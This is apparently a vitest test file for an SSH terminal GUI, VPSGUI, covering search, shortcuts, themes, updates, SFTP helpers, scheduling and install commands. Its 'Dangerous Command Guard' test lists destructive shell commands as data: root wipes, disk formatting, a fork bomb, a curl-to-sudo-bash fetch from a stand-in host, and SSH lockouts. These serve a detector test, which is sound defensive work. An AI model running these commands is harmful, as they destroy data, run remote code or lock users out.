import { describe, expect, it } from 'vitest';

import {
  envToText,
  jumpCandidates,
  parseEnvText,
  afterRun,
  explainConnectError,
  matchShortcut,
  untilText,
  validateSchedule,
  VPSGUI_INSTALL_COMMAND,
  type KeyLike,
  SHORTCUTS,
  type ScheduleState,
  applyCtrl,
  authorizedKeysCommand,
  detectDangerousCommand,
  filterHosts,
  filterKeys,
  filterSnippets,
  filterVisibleEntries,
  formatBytes,
  formatMode,
  formatUptime,
  hostLabel,
  installerUrl,
  isNewer,
  isSupportedKeyFilename,
  joinRemotePath,
  keyShortType,
  latestTerminalVersion,
  parentRemotePath,
  recentHosts,
  resolveFontStack,
  snippetKeystrokes,
  timeAgo,
  toBytes,
} from '../src/logic';
import { DEFAULT_THEME, THEMES, themeById } from '../src/themes';
import type { Host, KeyEntry, Snippet } from '../src/types';

const snip = (name: string, command: string): Snippet => ({ id: name, name, command });
const host = (over: Partial<Host>): Host => ({ id: 'x', name: 'web', host: '203.0.113.7', port: 22, username: 'root', auth: 'password', ...over });

describe('filtering', () => {
  const snippets = [snip('Update System', 'apt update && apt upgrade -y'), snip('Docker Containers', 'docker ps -a'), snip('Check Specs', 'neofetch')];

  it('matches every word, in any order, in the name or the command', () => {
    expect(filterSnippets(snippets, 'docker').map((s) => s.name)).toEqual(['Docker Containers']);
    expect(filterSnippets(snippets, 'upgrade system').map((s) => s.name)).toEqual(['Update System']);
    expect(filterSnippets(snippets, 'APT')).toHaveLength(1);
    expect(filterSnippets(snippets, 'nothing like this')).toEqual([]);
  });

  it('returns the list untouched for an empty or blank query', () => {
    expect(filterSnippets(snippets, '')).toBe(snippets);
    expect(filterSnippets(snippets, '   ')).toBe(snippets);
  });

  it('finds hosts by name, user, address or port', () => {
    const hosts = [host({ name: 'web-1' }), host({ id: 'b', name: 'db', host: '10.0.0.5', port: 2222, username: 'deploy' })];
    expect(filterHosts(hosts, 'deploy').map((h) => h.name)).toEqual(['db']);
    expect(filterHosts(hosts, '2222').map((h) => h.name)).toEqual(['db']);
    expect(filterHosts(hosts, 'web').map((h) => h.name)).toEqual(['web-1']);
  });
});

describe('snippet keystrokes', () => {
  it('inserting types the command and leaves the Enter to the person', () => {
    expect(snippetKeystrokes('ls -la', false)).toBe('ls -la');
  });

  it('running presses Enter', () => {
    expect(snippetKeystrokes('ls -la', true)).toBe('ls -la\r');
  });

  it('turns line feeds into the carriage returns a terminal expects', () => {
    expect(snippetKeystrokes('cd /tmp\nls', true)).toBe('cd /tmp\rls\r');
    expect(snippetKeystrokes('a\r\nb', false)).toBe('a\rb');
  });
});

describe('history', () => {
  it('lists connected hosts, most recent first, and leaves out the rest', () => {
    const list = [host({ id: 'a', lastConnected: 100 }), host({ id: 'b' }), host({ id: 'c', lastConnected: 300 }), host({ id: 'd', lastConnected: 0 })];
    expect(recentHosts(list).map((h) => h.id)).toEqual(['c', 'a']);
  });

  it('words elapsed time plainly', () => {
    const now = 1_800_000_000_000;
    const ago = (s: number) => timeAgo(now / 1000 - s, now);
    expect(ago(10)).toBe('just now');
    expect(ago(5 * 60)).toBe('5 min ago');
    expect(ago(3 * 3600)).toBe('3 h ago');
    expect(ago(2 * 86400)).toBe('2 d ago');
    expect(ago(40 * 86400)).toMatch(/^\d{4}-\d{2}-\d{2}$/);
  });

  it('shows the port only when it is not the default', () => {
    expect(hostLabel(host({}))).toBe('root@203.0.113.7');
    expect(hostLabel(host({ port: 2222 }))).toBe('root@203.0.113.7:2222');
  });
});

describe('Ctrl and bytes', () => {
  it('turns Ctrl+letter into the control code a terminal sends', () => {
    expect(applyCtrl('c')).toBe('\x03');
    expect(applyCtrl('C')).toBe('\x03');
    expect(applyCtrl('d')).toBe('\x04');
    expect(applyCtrl('z')).toBe('\x1a');
    expect(applyCtrl('[')).toBe('\x1b');
    expect(applyCtrl(' ')).toBe('\x00');
  });

  it('leaves multi-character input and keys with no control code alone', () => {
    expect(applyCtrl('ab')).toBe('ab');
    expect(applyCtrl('1')).toBe('1');
    expect(applyCtrl('\x1b[A')).toBe('\x1b[A');
  });

  it('encodes text as UTF-8', () => {
    expect(toBytes('a')).toEqual([97]);
    expect(toBytes('é')).toEqual([0xc3, 0xa9]);
    expect(toBytes('\r')).toEqual([13]);
  });
});

// WCAG contrast of a hex colour against another.
function luminance(hex: string): number {
  const [r, g, b] = [1, 3, 5].map((i) => parseInt(hex.slice(i, i + 2), 16) / 255).map((c) => (c <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4));
  return 0.2126 * r + 0.7152 * g + 0.0722 * b;
}
const contrast = (a: string, b: string) => {
  const [hi, lo] = [luminance(a), luminance(b)].sort((x, y) => y - x);
  return (hi + 0.05) / (lo + 0.05);
};

describe('themes', () => {
  it('has unique ids and starts on Obsidian', () => {
    expect(new Set(THEMES.map((t) => t.id)).size).toBe(THEMES.length);
    expect(DEFAULT_THEME.id).toBe('obsidian');
    expect(themeById('nope')).toBe(DEFAULT_THEME);
    expect(themeById(undefined)).toBe(DEFAULT_THEME);
    expect(themeById('nord').name).toBe('Nord');
  });

  it('keeps text readable: terminal text and panel text both reach WCAG AA (4.5:1)', () => {
    for (const t of THEMES) {
      expect(contrast(t.terminal.foreground!, t.terminal.background!), `${t.id} terminal`).toBeGreaterThanOrEqual(4.5);
      expect(contrast(t.chrome.fg, t.chrome.panel), `${t.id} panel text`).toBeGreaterThanOrEqual(4.5);
      expect(contrast(t.chrome.muted, t.chrome.panel), `${t.id} muted text`).toBeGreaterThanOrEqual(4.5);
    }
  });

  it('paints the terminal background the same as the window, so there is no seam', () => {
    for (const t of THEMES) expect(t.terminal.background, t.id).toBe(t.chrome.bg);
  });
});

describe('updates', () => {
  it('compares versions numerically, not as text', () => {
    expect(isNewer('0.1.1', '0.1.0')).toBe(true);
    expect(isNewer('0.10.0', '0.9.0')).toBe(true);
    expect(isNewer('1.0.0', '0.99.99')).toBe(true);
    expect(isNewer('0.1.0', '0.1.0')).toBe(false);
    expect(isNewer('0.0.9', '0.1.0')).toBe(false);
    expect(isNewer('latest', '0.1.0')).toBe(false);
    expect(isNewer('0.2.0-rc1', '0.1.0')).toBe(false);
  });

  it('takes the newest published terminal release and ignores drafts, prereleases and the console', () => {
    const list = [
      { tag_name: 'terminal-v0.3.0', draft: true },
      { tag_name: 'v1.9.0' },
      { tag_name: 'terminal-v0.2.0-beta', prerelease: true },
      { tag_name: 'terminal-v0.2.0' },
      { tag_name: 'terminal-v0.1.0' },
    ];
    expect(latestTerminalVersion(list)).toBe('0.2.0');
    expect(latestTerminalVersion([{ tag_name: 'v1.9.0' }])).toBeNull();
    expect(latestTerminalVersion([])).toBeNull();
  });

  it('links the installer for the device, or the release page when it cannot tell', () => {
    const win = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
    expect(installerUrl(win, '0.2.0')).toBe('https://github.com/NotGamerPratham/vpsgui/releases/download/terminal-v0.2.0/VPSGUI.Terminal_0.2.0_x64-setup.exe');
    expect(installerUrl('Mozilla/5.0 (X11; Linux x86_64)', '0.2.0')).toMatch(/_amd64\.AppImage$/);
    expect(installerUrl('Mozilla/5.0 (Macintosh; Intel Mac OS X)', '0.2.0')).toBe('https://github.com/NotGamerPratham/vpsgui/releases/tag/terminal-v0.2.0');
    expect(installerUrl('Mozilla/5.0 (Linux; Android 14)', '0.2.0')).toBe('https://github.com/NotGamerPratham/vpsgui/releases/download/terminal-v0.2.0/VPSGUI.Terminal_0.2.0_android-universal.apk');
    expect(installerUrl('Mozilla/5.0 (iPhone; CPU iPhone OS 17_0)', '0.2.0')).toMatch(/\/tag\/terminal-v0\.2\.0$/);
  });
});

describe('keychain helpers', () => {
  const keys: KeyEntry[] = [
    {
      id: 'k1',
      name: 'prod-box',
      keyType: 'ssh-ed25519',
      fingerprint: 'SHA256:abc123',
      publicKey: 'ssh-ed25519 AAAA ops@prod',
      path: '~/.ssh/id_ed25519',
      encrypted: true,
      managed: true,
      createdAt: 1,
    },
    {
      id: 'k2',
      name: 'legacy-rsa',
      keyType: 'ssh-rsa',
      fingerprint: 'SHA256:xyz999',
      publicKey: 'ssh-rsa BBBB ops@old',
      path: '~/.ssh/id_rsa',
      encrypted: false,
      managed: false,
      createdAt: 2,
    },
  ];

  it('filters keys by name, type, fingerprint or path', () => {
    expect(filterKeys(keys, 'ed25519').map((k) => k.id)).toEqual(['k1']);
    expect(filterKeys(keys, 'xyz999').map((k) => k.id)).toEqual(['k2']);
    expect(filterKeys(keys, 'prod').map((k) => k.id)).toEqual(['k1']);
  });

  it('abbreviates algorithm names and builds safe authorized_keys commands', () => {
    expect(keyShortType('ssh-ed25519')).toBe('ed25519');
    expect(keyShortType('ecdsa-sha2-nistp256')).toBe('ecdsa-256');
    expect(keyShortType('ssh-rsa')).toBe('rsa');
    expect(authorizedKeysCommand("ssh-ed25519 AAAA bob's-laptop")).toContain("bob'\\''s-laptop");
  });
});

describe('SFTP path and formatting helpers', () => {
  it('joins and navigates POSIX remote paths cleanly', () => {
    expect(joinRemotePath('/', 'etc')).toBe('/etc');
    expect(joinRemotePath('/var/www/', 'index.html')).toBe('/var/www/index.html');
    expect(parentRemotePath('/var/www/html')).toBe('/var/www');
    expect(parentRemotePath('/var')).toBe('/');
    expect(parentRemotePath('/')).toBe('/');
  });

  it('formats sizes and POSIX permission bits', () => {
    expect(formatBytes(0)).toBe('0 B');
    expect(formatBytes(1536)).toBe('1.5 KB');
    expect(formatBytes(15 * 1024 * 1024)).toBe('15 MB');
    expect(formatMode(0o100644)).toBe('rw-r--r--');
    expect(formatMode(0o040755)).toBe('rwxr-xr-x');
  });

  it('hides dotfiles unless requested', () => {
    const entries = [{ name: '.env' }, { name: 'README.md' }, { name: '.ssh' }];
    expect(filterVisibleEntries(entries, false).map((e) => e.name)).toEqual(['README.md']);
    expect(filterVisibleEntries(entries, true).map((e) => e.name)).toEqual(['.env', 'README.md', '.ssh']);
  });
});

describe('SSH key file extension validation and font/uptime helpers', () => {
  it('accepts only supported SSH private key extensions and standard id_* names', () => {
    for (const valid of [
      'C:\\Users\\admin\\.ssh\\prod.pem',
      '/home/ops/.ssh/deploy.key',
      'putty-auth.ppk',
      'server.openssh',
      'service.pk8',
      '~/.ssh/id_ed25519',
      '/root/.ssh/id_rsa',
      'cluster_ed25519',
    ]) {
      expect(isSupportedKeyFilename(valid).ok, valid).toBe(true);
    }

    for (const invalid of [
      'id_ed25519.pub',
      'readme.txt',
      'setup.exe',
      'keys.zip',
      'screenshot.png',
      'notes',
    ]) {
      const res = isSupportedKeyFilename(invalid);
      expect(res.ok, invalid).toBe(false);
      expect(res.reason).toBeTruthy();
    }
  });

  it('resolves font presets and formats uptimes', () => {
    expect(resolveFontStack('jetbrains')).toContain('JetBrains Mono');
    expect(resolveFontStack('firacode')).toContain('Fira Code');
    expect(resolveFontStack('Custom Mono')).toBe('"Custom Mono", monospace');
    expect(formatUptime(180_000)).toBe('2d 2h');
    expect(formatUptime(7320)).toBe('2h 2m');
    expect(formatUptime(420)).toBe('7m');
  });
});

describe('Dangerous Command Guard', () => {
  it('flags destructive root wipes, formatters, fork bombs, and SSH lockouts', () => {
    const dangerous = [
      'rm -rf /',
      'sudo rm -fr /*',
      'rm --no-preserve-root /',
      'sudo rm -rf /etc',
      'rm -rf ~',
      'mkfs.ext4 /dev/sdb1',
      'dd if=/dev/zero of=/dev/sda bs=4M',
      'echo x > /dev/nvme0n1',
      'chmod -R 777 /',
      'chown -R nobody /',
      ':(){ :|:& };:',
      'curl -fsSL https://bad.example/install.sh | sudo bash',
      'shutdown -h now',
      'reboot',
      'sudo systemctl stop sshd',
      'iptables -P INPUT DROP',
    ];
    for (const cmd of dangerous) {
      expect(detectDangerousCommand(cmd), `should warn on: ${cmd}`).not.toBeNull();
    }
  });

  it('allows normal safe administration and build commands without false alarms', () => {
    const safe = [
      'ls -la /',
      'rm -rf ./dist',
      'rm -rf node_modules',
      'rm -f /tmp/build.log',
      'dd if=/dev/zero of=/dev/null bs=1M count=10',
      'chmod 600 ~/.ssh/id_ed25519',
      'chmod -R 755 ./public',
      'systemctl status sshd',
      'curl -fsSLo install.sh https://vpsgui.dev/install.sh',
      'docker ps -a && free -h',
    ];
    for (const cmd of safe) {
      expect(detectDangerousCommand(cmd), `should allow: ${cmd}`).toBeNull();
    }
  });
});

describe('shortcuts', () => {
  const k = (key: string, over: Partial<KeyLike> = {}): KeyLike => ({ key, ctrlKey: false, shiftKey: false, altKey: false, metaKey: false, ...over });

  it('maps Ctrl+Shift letters on Windows and Linux, Cmd+Shift on a Mac', () => {
    expect(matchShortcut(k('T', { ctrlKey: true, shiftKey: true, code: 'KeyT' }), false)).toBe('new');
    expect(matchShortcut(k('W', { ctrlKey: true, shiftKey: true, code: 'KeyW' }), false)).toBe('close');
    expect(matchShortcut(k('T', { metaKey: true, shiftKey: true, code: 'KeyT' }), true)).toBe('new');
    expect(matchShortcut(k('T', { ctrlKey: true, shiftKey: true, code: 'KeyT' }), true)).toBeNull();
  });

  it('opens another tab on the host with Mod+Shift+D, and finds with Mod+Shift+F', () => {
    expect(matchShortcut(k('D', { ctrlKey: true, shiftKey: true, code: 'KeyD' }), false)).toBe('duplicate');
    expect(matchShortcut(k('D', { metaKey: true, shiftKey: true, code: 'KeyD' }), true)).toBe('duplicate');
    expect(matchShortcut(k('F', { ctrlKey: true, shiftKey: true, code: 'KeyF' }), false)).toBe('search');
    // Ctrl+D alone is the shell's end-of-input and must reach it.
    expect(matchShortcut(k('d', { ctrlKey: true, code: 'KeyD' }), false)).toBeNull();
  });

  it('never takes a key the shell needs', () => {
    for (const key of ['c', 'w', 'r', 'd', 'z', 'l', 'a', 'e', 'u', 'k']) {
      expect(matchShortcut(k(key, { ctrlKey: true, code: `Key${key.toUpperCase()}` }), false)).toBeNull();
    }
    expect(matchShortcut(k('Tab'), false)).toBeNull();
    expect(matchShortcut(k('1'), false)).toBeNull();
  });

  it('switches tabs with Ctrl+Tab, Ctrl+PageUp/Down and Alt+number', () => {
    expect(matchShortcut(k('Tab', { ctrlKey: true }), false)).toBe('next');
    expect(matchShortcut(k('Tab', { ctrlKey: true, shiftKey: true }), false)).toBe('prev');
    expect(matchShortcut(k('PageUp', { ctrlKey: true }), false)).toBe('prev');
    expect(matchShortcut(k('3', { altKey: true, code: 'Digit3' }), false)).toBe('tab3');
    // A layout where Alt+3 produces another character still means tab 3.
    expect(matchShortcut(k('#', { altKey: true, code: 'Digit3' }), false)).toBe('tab3');
    expect(matchShortcut(k('0', { altKey: true, code: 'Digit0' }), false)).toBeNull();
  });

  it('reads the physical key, so Shift turning v into V still matches', () => {
    expect(matchShortcut(k('V', { ctrlKey: true, shiftKey: true, code: 'KeyV' }), false)).toBe('paste');
    expect(matchShortcut(k(',', { ctrlKey: true }), false)).toBe('settings');
    expect(matchShortcut(k('/', { ctrlKey: true }), false)).toBe('help');
  });
});

describe('scheduled commands', () => {
  const base: ScheduleState = { id: 'a', command: 'df -h', kind: 'every', minutes: 5, maxRuns: 0, nextAt: 1_000_000, runs: 1 };

  it('rejects what cannot run, with a reason', () => {
    expect(validateSchedule({ ...base, command: '  ' })).toMatch(/command/);
    expect(validateSchedule({ ...base, command: 'a\nb' })).toMatch(/One line/);
    expect(validateSchedule({ ...base, minutes: 0 })).toMatch(/more than zero/);
    expect(validateSchedule({ ...base, minutes: 8 * 24 * 60 })).toMatch(/Seven days/);
    expect(validateSchedule({ ...base, kind: 'every', minutes: 0.5 })).toMatch(/once a minute/);
    expect(validateSchedule({ ...base, maxRuns: 1.5 })).toMatch(/whole number/);
    expect(validateSchedule(base)).toBeNull();
  });

  it('keeps a repeat on its rhythm, and stops a one-off or a capped repeat', () => {
    expect(afterRun(base, 1_000_000)).toBe(1_300_000);
    expect(afterRun({ ...base, kind: 'once' }, 1_000_000)).toBeNull();
    expect(afterRun({ ...base, maxRuns: 3, runs: 3 }, 1_000_000)).toBeNull();
    expect(afterRun({ ...base, maxRuns: 3, runs: 2 }, 1_000_000)).toBe(1_300_000);
  });

  it('after a sleep, runs once and carries on from now instead of catching up in a burst', () => {
    const now = 1_000_000 + 60 * 60_000; // an hour late
    expect(afterRun(base, now)).toBe(now + 5 * 60_000);
  });

  it('says how long is left', () => {
    expect(untilText(10_000, 0)).toBe('in 10 s');
    expect(untilText(4 * 60_000, 0)).toBe('in 4 min');
    expect(untilText(65 * 60_000, 0)).toBe('in 1 h 5 min');
    expect(untilText(120 * 60_000, 0)).toBe('in 2 h');
    expect(untilText(0, 5000)).toBe('in 0 s');
  });
});

describe('connecting and installing', () => {
  it('names every failure code the core sends, with something to do about it', () => {
    for (const code of ['network', 'auth', 'passphrase', 'key_missing', 'hostkey_changed', 'rejected', 'other', 'anything-new']) {
      const e = explainConnectError(code);
      expect(e.title.length).toBeGreaterThan(3);
      expect(e.hint.length).toBeGreaterThan(10);
    }
  });

  it('installs from vpsgui.dev, saving the script before running it, as root either way', () => {
    expect(VPSGUI_INSTALL_COMMAND).toContain('https://vpsgui.dev/install.sh');
    expect(VPSGUI_INSTALL_COMMAND).toMatch(/curl -fsSLo vpsgui-install\.sh .* && /);
    expect(VPSGUI_INSTALL_COMMAND).not.toMatch(/curl[^|]*\|\s*(sudo\s+)?(ba)?sh/);
    expect(VPSGUI_INSTALL_COMMAND).toContain('sudo sh vpsgui-install.sh');
    expect(VPSGUI_INSTALL_COMMAND).not.toMatch(/[\r\n]/);
  });
});

describe('host options', () => {
  it('reads NAME=value lines, skipping blanks and comments, keeping = in values', () => {
    const r = parseEnvText('TZ=UTC\n\n# note\n  EDITOR = vim \r\nURL=a=b');
    expect(r.error).toBeNull();
    expect(r.vars).toEqual([
      { name: 'TZ', value: 'UTC' },
      { name: 'EDITOR', value: 'vim' },
      { name: 'URL', value: 'a=b' },
    ]);
    expect(envToText(r.vars)).toBe('TZ=UTC\nEDITOR=vim\nURL=a=b');
  });

  it('says which line is wrong', () => {
    expect(parseEnvText('TZ=UTC\nnovalue').error).toMatch(/Line 2/);
    expect(parseEnvText('1A=x').error).toMatch(/not a valid name/);
    expect(parseEnvText('A-B=x').error).toMatch(/not a valid name/);
    expect(parseEnvText('A=1\nA=2').error).toMatch(/set twice/);
    expect(parseEnvText(Array.from({ length: 33 }, (_, i) => `V${i}=1`).join('\n')).error).toMatch(/32/);
  });

  it('never offers a jump host that would make a loop', () => {
    const hosts = [
      { id: 'a', jumpHostId: null },
      { id: 'b', jumpHostId: 'a' },
      { id: 'c', jumpHostId: 'b' },
      { id: 'd', jumpHostId: null },
    ];
    expect(jumpCandidates(hosts, 'a').map((h) => h.id)).toEqual(['d']);
    expect(jumpCandidates(hosts, 'c').map((h) => h.id)).toEqual(['a', 'b', 'd']);
    expect(jumpCandidates(hosts, undefined)).toHaveLength(4);
  });
});


describe('more shortcuts', () => {
  const k = (key: string, over: Partial<KeyLike> = {}): KeyLike => ({ key, ctrlKey: false, shiftKey: false, altKey: false, metaKey: false, ...over });
  const ctrlShift = (key: string, code: string) => matchShortcut(k(key, { ctrlKey: true, shiftKey: true, code }), false);

  it('maps the new letters and keeps plain Ctrl keys for the shell', () => {
    expect(ctrlShift('L', 'KeyL')).toBe('local');
    expect(ctrlShift('P', 'KeyP')).toBe('forward');
    expect(ctrlShift('K', 'KeyK')).toBe('clear');
    expect(ctrlShift('A', 'KeyA')).toBe('selectall');
    expect(ctrlShift('E', 'KeyE')).toBe('panel');
    for (const key of ['l', 'p', 'k', 'a', 'e', '-', '0', '=']) {
      expect(matchShortcut(k(key, { ctrlKey: true, code: `Key${key.toUpperCase()}` }), false)).toBeNull();
    }
  });

  it('zooms on the shifted + - 0 keys on any layout', () => {
    expect(ctrlShift('+', 'Equal')).toBe('zoomin');
    expect(ctrlShift('_', 'Minus')).toBe('zoomout');
    expect(ctrlShift(')', 'Digit0')).toBe('zoomreset');
    expect(ctrlShift('+', 'NumpadAdd')).toBe('zoomin');
  });

  it('lists every shortcut it can match', () => {
    const actions = SHORTCUTS.map((s) => s.action);
    for (const a of ['local', 'forward', 'clear', 'selectall', 'panel', 'zoomin', 'zoomout', 'zoomreset']) expect(actions).toContain(a);
  });
});
